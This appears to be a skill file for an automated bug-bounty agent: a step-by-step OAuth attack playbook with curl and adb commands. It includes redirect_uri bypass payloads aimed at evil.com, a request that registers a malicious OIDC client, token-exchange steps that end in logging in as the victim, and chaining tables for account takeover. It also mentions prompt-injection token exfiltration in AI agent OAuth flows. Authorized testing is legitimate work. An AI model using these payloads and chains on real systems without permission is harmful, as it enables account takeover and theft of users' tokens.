---
name: hunt-oauth
description: Hunting skill for oauth vulnerabilities. Built from 19 public bug bounty reports. Use when hunting oauth on any target.
sources: github, hackerone_public, salt_labs, descope, detectify_labs, harel_research
report_count: 22
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "/oauth/authorize, /oauth/token, /connect/authorize"
  - "/auth/callback, /oauth/callback, /login?redirect_uri="
  - "Location: https://accounts.example.com/oauth/..."
  - "Set-Cookie: oauth_state=, WWW-Authenticate: Bearer"
  - "Social login buttons (Google, Facebook, Apple)"
  - ".well-known/openid-configuration present"
  - "Android intent-filter handling http:// or custom scheme URIs"
requires:
  - "target with OAuth/OIDC login flow (social login, SSO, or API OAuth)"
skip_if:
  - "target uses only forms-based auth with no OAuth/OIDC/social login"
related_skills:
  hunt-subdomain: "dangling subdomain + redirect_uri wildcard = highest-impact OAuth chain → ATO"
  hunt-ato: "OAuth state-CSRF = textbook ATO-via-account-linking"
  hunt-llm-ai: "agentic AI OAuth flows (ChatGPT plugins, MCP servers) — indirect prompt injection → token exfil"
  hunt-saml: "SAML IdP-level XSW → SP issues OAuth token with admin identity"
  hunt-open-redirect: "open redirect on whitelisted domain chains into redirect_uri bypass"
  security-arsenal: "redirect_uri bypass table + open-redirect chain catalog"
  triage-validation: "state-only leak = Low; token/code leak with exchange demo = Critical"

## CONTEXT

- Weak redirect_uri validation (startsWith/prefix instead of exact match) is highest-yield target
- Missing/unvalidated state parameter enables CSRF account-linking ATO
- Mobile deep link handlers (push_notification_webview) often trust all input URLs
- Client secrets embedded in mobile APKs enable arbitrary redirect_uri token requests
- Callback pages with tokens in URL leak via Referer to analytics/CDN/language-switcher
- OIDC email claim (Azure AD) is mutable + unverified — RP keying on email = instant ATO
- Cross-client token replay: Facebook token for attacker.app replayed to victim RP without aud check
- Browser-parse vs server-parse: @ in URL authority section = userinfo delimiter (evil.com); @ after first / = path char (stays on legit host)
- PKCE may not be enforced for all clients — legacy/mobile clients often exempt
- response_type switching (code→token) + postMessage gadgets = "dirty dancing" token theft

## GRAPH

### 1. ENUMERATE_OAUTH
type: act
action: "Spider for all OAuth entry points and map the flow"
run: |
  # Find OAuth endpoints
  curl -s "https://$TARGET/.well-known/openid-configuration" | python3 -m json.tool
  curl -s "https://$TARGET/.well-known/oauth-authorization-server" | python3 -m json.tool
  grep -rE "(redirect_uri|client_id|response_type|oauth_token|access_token|push_notification_webview)" recon/$TARGET/*.js
  # For mobile: apktool d app.apk && grep -r "redirect_uri\|intent://\|deeplink\|scheme://" .
→ 2. MAP_FLOW

### 2. MAP_FLOW
type: act
action: "Capture full OAuth flow: authorization request params and callback handling"
run: |
  # In Burp, capture:
  # - Authorization request: client_id, redirect_uri, state, nonce, response_type, scope
  # - Callback: where tokens/codes land, what validates state/nonce
  # Note client_id and registered redirect_uri for reference
→ 3. REDIRECT_URI_BYPASS

### 3. REDIRECT_URI_BYPASS
type: probe
action: "Test redirect_uri validation — highest yield OAuth attack"
run: |
  # Host confusion
  curl -v "https://$TARGET/oauth/authorize?client_id=$CID&redirect_uri=https://legit.com.evil.com/cb&response_type=code&state=test"
  curl -v "https://$TARGET/oauth/authorize?client_id=$CID&redirect_uri=https://legit.com@evil.com/cb&response_type=code&state=test"
  # Path traversal
  curl -v "https://$TARGET/oauth/authorize?client_id=$CID&redirect_uri=https://legit.com/oauth/callback/../../redirect?url=https://evil.com&response_type=code&state=test"
  # Parameter pollution
  curl -v "https://$TARGET/oauth/authorize?client_id=$CID&redirect_uri=https://legit.com/cb&redirect_uri=https://evil.com/cb&response_type=code&state=test"
  # Open redirect chain (find open redirect on legit domain first)
  curl -v "https://$TARGET/oauth/authorize?client_id=$CID&redirect_uri=https://legit.com/logout?next=https://evil.com&response_type=code&state=test"
  # IDN homograph
  curl -v "https://$TARGET/oauth/authorize?client_id=$CID&redirect_uri=https://oauth.%C5%A1emrush.com/cb&response_type=code&state=test"
note: "ALWAYS headless-test final navigation in a real browser before writing as ATO. Server-side accept + browser stays on legit host = NOT ATO. WHATWG URL parser: @ before first / = userinfo (evil.com); @ after first / = path char (legit host)"
pass: "server redirects with code/token to attacker-controlled host" → 4. BROWSER_VERIFY_REDIRECT
fail: "all redirect_uri variants rejected" → 5. STATE_CSRF

### 4. BROWSER_VERIFY_REDIRECT
type: probe
action: "Confirm in a real browser that the redirect actually lands on attacker host"
run: |
  # Open in Chromium/CloakBrowser:
  # https://$TARGET/oauth/authorize?client_id=$CID&redirect_uri=<bypass_url>&response_type=code
  # Verify: does the browser navigate to evil.com with the code/token?
note: "Server-side string-startswith passes URLs the browser routes to legitimate host. Test with actual browser, not curl"
pass: "browser navigates to attacker host with code/token in URL" → 11. EXCHANGE_AND_VERIFY
fail: "browser stays on legitimate host despite server accepting" → 5. STATE_CSRF

### 5. STATE_CSRF
type: probe
action: "Test state parameter for CSRF account-linking"
run: |
  # Remove state entirely
  curl -v "https://$TARGET/oauth/authorize?client_id=$CID&redirect_uri=$REDIR&response_type=code"
  # Reuse fixed state across sessions
  # Check if state is validated server-side or only client-side
  # Attack: initiate flow with attacker account, capture code, craft callback URL with attacker's code
  # Force victim to visit: https://$TARGET/oauth/callback?code=ATTACKER_CODE&state=FIXED_VALUE
pass: "flow completes without state, or state not bound to session" → 11. EXCHANGE_AND_VERIFY
fail: "state properly validated and session-bound" → 6. NONCE_REPLAY

### 6. NONCE_REPLAY
type: probe
action: "Test nonce validation — capture from one flow, replay in another"
run: |
  # Check if nonce is validated after token exchange
  # Test if nonce can be extracted via Referer leak on callback page
  # Test if nonce is validated on initial request but not on token refresh
pass: "nonce not validated or replayable" → 11. EXCHANGE_AND_VERIFY
fail: "nonce properly validated" → 7. AUTH_STEP_SKIP

### 7. AUTH_STEP_SKIP
type: probe
action: "Test if multi-step auth sequence can be skipped (email verify → OAuth grant)"
run: |
  # Call token endpoint directly with unverified account
  curl -X POST "https://$TARGET/oauth/token" \
    -d "grant_type=authorization_code&code=$CODE&client_id=$CID&redirect_uri=$REDIR"
  # Test password grant with unverified email
  curl -X POST "https://$TARGET/oauth/token" \
    -d "grant_type=password&username=unverified@evil.com&password=pass&client_id=$CID"
note: "GitLab pattern: /oauth/token performs no verification status check, only validates credentials"
pass: "token issued for unverified/incomplete account" → 11. EXCHANGE_AND_VERIFY
fail: "verification enforced" → 8. REFERRER_LEAK

### 8. REFERRER_LEAK
type: probe
action: "Check if callback page leaks tokens via Referer header to third-party resources"
run: |
  # After OAuth callback landing with tokens in URL:
  # Check outbound requests for Referer containing access_token or code
  # Look at: language switchers, analytics calls, social share buttons, CDN requests
  grep -r "fetch\|XMLHttpRequest\|img.src\|script.src" /tmp/callback_page.html
  # Check postMessage handlers that read window.location.hash
note: "Rockstar Games pattern: language-switcher GET request leaks full URL with Facebook access_token via Referer"
pass: "token/code visible in Referer to third-party" → 11. EXCHANGE_AND_VERIFY
fail: "no leakage" → 9. MOBILE_DEEPLINK

### 9. MOBILE_DEEPLINK
type: probe
action: "Test mobile deep link handlers for arbitrary URL loading"
run: |
  # Android ADB
  adb shell am start -a android.intent.action.VIEW \
    -d "target-app://push_notification_webview?url=https://evil.com/steal_oauth"
  # Web-based intent URI
  # <a href="intent://push_notification_webview?url=https://evil.com#Intent;scheme=target-app;package=com.target.app;end">
  # Try URL encoding, double encoding, Unicode normalization, null bytes
note: "PayPal/Venmo pattern: push_notification_webview accepts arbitrary URL → WebView navigates to attacker → captures OAuth token"
pass: "deep link handler navigates to attacker URL" → 11. EXCHANGE_AND_VERIFY
fail: "deep link validates host" → 10. OIDC_REGISTRATION

### 10. OIDC_REGISTRATION
type: probe
action: "Check for open OIDC dynamic registration and cross-client token confusion"
run: |
  # Check if registration endpoint is open
  curl -s "https://$TARGET/.well-known/openid-configuration" | jq '.registration_endpoint'
  # Register malicious client
  curl -X POST "https://$TARGET/connect/register" \
    -H "Content-Type: application/json" \
    -d '{"client_name":"legit-app","redirect_uris":["https://attacker/cb"]}'
  # Cross-client token replay: mint token for client A, test on client B
  curl "https://api.app-b.com/admin" -H "Authorization: Bearer $TOKEN_FROM_APP_A"
  # prompt=none silent re-auth
  curl -v "https://$TARGET/authorize?client_id=$CID&redirect_uri=$REDIR&response_type=code&state=XYZ&prompt=none"
note: "nOAuth/Azure AD: mutable email claim → RP keying on email = instant ATO. Pass-The-Token: Facebook token for attacker.app replayed to victim RP"
pass: "open registration or cross-client token accepted" → 11. EXCHANGE_AND_VERIFY
fail: "no registration, tokens properly scoped" → 13. NOT_VULNERABLE

### 11. EXCHANGE_AND_VERIFY
type: extract
action: "Exchange captured code for token and demonstrate full ATO chain"
run: |
  # Exchange code for token
  TOKEN=$(curl -s -X POST "https://$TARGET/oauth/token" \
    -d "grant_type=authorization_code&code=$CAPTURED_CODE&client_id=$CID&redirect_uri=$REDIR" | jq -r .access_token)
  # Verify: access victim's account
  curl -s "https://$TARGET/api/me" -H "Authorization: Bearer $TOKEN"
note: "The exchange-the-code step is non-negotiable. State-only leakage without token exchange = Low"
pass: "authenticated as victim with stolen token" → 12. WRITE_FINDING
fail: "code expired or exchange failed" → 13. NOT_VULNERABLE

### 12. WRITE_FINDING
type: report
severity: Critical
title: "OAuth {subclass} — {method} on {endpoint}"
evidence:
  - "full chain: crafted URL → victim click → code/token lands on attacker → exchange → authenticated as victim"
  - "Burp request/response for each step"
  - "browser screenshot showing attacker authenticated as victim"
  - "for mobile: ADB command + screen recording"
  - "for Referer leak: HTTP log showing token in Referer header"
escalate:
  - "redirect_uri bypass → chain with subdomain takeover for reliable exploitation"
  - "state CSRF → account-linking ATO at scale"
  - "cross-client token replay → multi-service ATO"

### 13. NOT_VULNERABLE
type: report
severity: none
action: "No exploitable OAuth vulnerability confirmed. Record tested vectors in brain."

## PAYLOADS

### redirect_uri_bypasses
context: "redirect_uri validation bypass payloads"
values: |
  Host confusion:        https://legit.com.evil.com, https://legit.com@evil.com
  Path traversal:        https://legit.com/callback/../../redirect?url=https://evil.com
  Open redirect chain:   https://legit.com/logout?next=https://evil.com
  Parameter pollution:   ?redirect_uri=https://legit.com/cb&redirect_uri=https://evil.com/cb
  Encoded slashes:       https://legit.com%2F@evil.com, https://legit.com%252F..%252F..evil.com
  IDN homograph:         https://oauth.šemrush.com/cb (punycode xn--emrush-9jb.com)
  Fragment injection:    https://evil.com#legit.com

### bypass_defenses
context: "Bypass techniques for specific OAuth defenses"
values: |
  Exact-match redirect_uri: find open redirect on whitelisted domain, use as redirect_uri
  State required: check if bound to session or just format-validated; check PKCE enforcement
  Fragment-only token: check if callback JS reads location.hash → postMessage/analytics leak
  Mobile host validation: URL encoding, double encoding, Unicode normalization, null bytes
  Short-lived codes: Referer leakage + fast receiver still works; CSRF timing less critical
  PKCE enforcement: test with code_challenge omitted — if tokens still issue, not enforced
  Nonce validation: check if client-side only JS validation; test on token refresh path

## VALIDATION

Before reporting, answer ALL three:

1. **What can the attacker DO?** Must complete: "crafted URL → victim clicks → code/token redirects to attacker → exchange for access token → logged in as victim." If you can't complete the full chain, it may be informational only.
2. **What does the victim LOSE?** Minimum: authenticated session (account access). Higher: linked accounts, payment methods, private data. Identity-only disclosure without access = lower severity.
3. **Can it be reproduced in 10 minutes from scratch?** Fresh browser, no prior state, unauthenticated to authenticated-as-victim in 10 minutes. If it requires lucky timing or specific victim behavior beyond "click a link," document dependencies.

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| redirect_uri bypass + dangling subdomain | hunt-subdomain: claim subdomain → host receiver | Reliable ATO at scale |
| Missing state parameter | hunt-ato: account-linking CSRF | Victim's account linked to attacker's IdP |
| Referrer token leak | Direct: harvest from server logs/analytics | Cross-platform ATO (Facebook token) |
| Mobile deep link hijack | Direct: WebView captures OAuth callback | Full mobile account takeover |
| Cross-client token replay | Direct: attacker.app token → victim RP API | Multi-service account compromise |
| OIDC open registration | Direct: register malicious client with attacker redirect_uri | Token theft via registered client |
| response_type switch + postMessage | Direct: "dirty dancing" token interception | ATO without XSS |

## REFERENCES

- Semrush H1 #861940: IDN-homograph redirect_uri bypass — punycode confusable host passed Latin-only validator (2020)
- Bohemia Interactive H1 #405100: redirect_uri regex bypass → full token-leak PoC (2018)
- pixiv H1 #1861974: path-traversal redirect_uri — server normalized after validation — $2,000 (2023)
- Slack H1 #2575: redirect_uri domain-suffix bypass — endsWith() instead of strict host equality (2013, foundational)
- Booking.com (Salt Labs): open-redirect on whitelisted domain + redirect_uri + response_type swap → ATO (~500M MAU, 2023)
- Expo.io CVE-2023-28131: unvalidated returnUrl in OAuth proxy → cross-app code theft — CVSS 9.6 (2023)
- Azure AD "nOAuth" (Descope): mutable unverified email claim → RP keying on email = instant ATO (2023)
- Grammarly/Vidio/Bukalapak (Salt Labs): missing aud validation on Facebook token → cross-client replay → ~1B account exposure (2023)
- Zoom (Harel): response_type swap + lax postMessage + cookie-tossing → "dirty dancing" ATO — $15,000 (2024)
- Detectify "Dirty Dancing" (Rosén): response-type switching + postMessage gadgets → token theft without XSS — PortSwigger Top 10 2022 #1
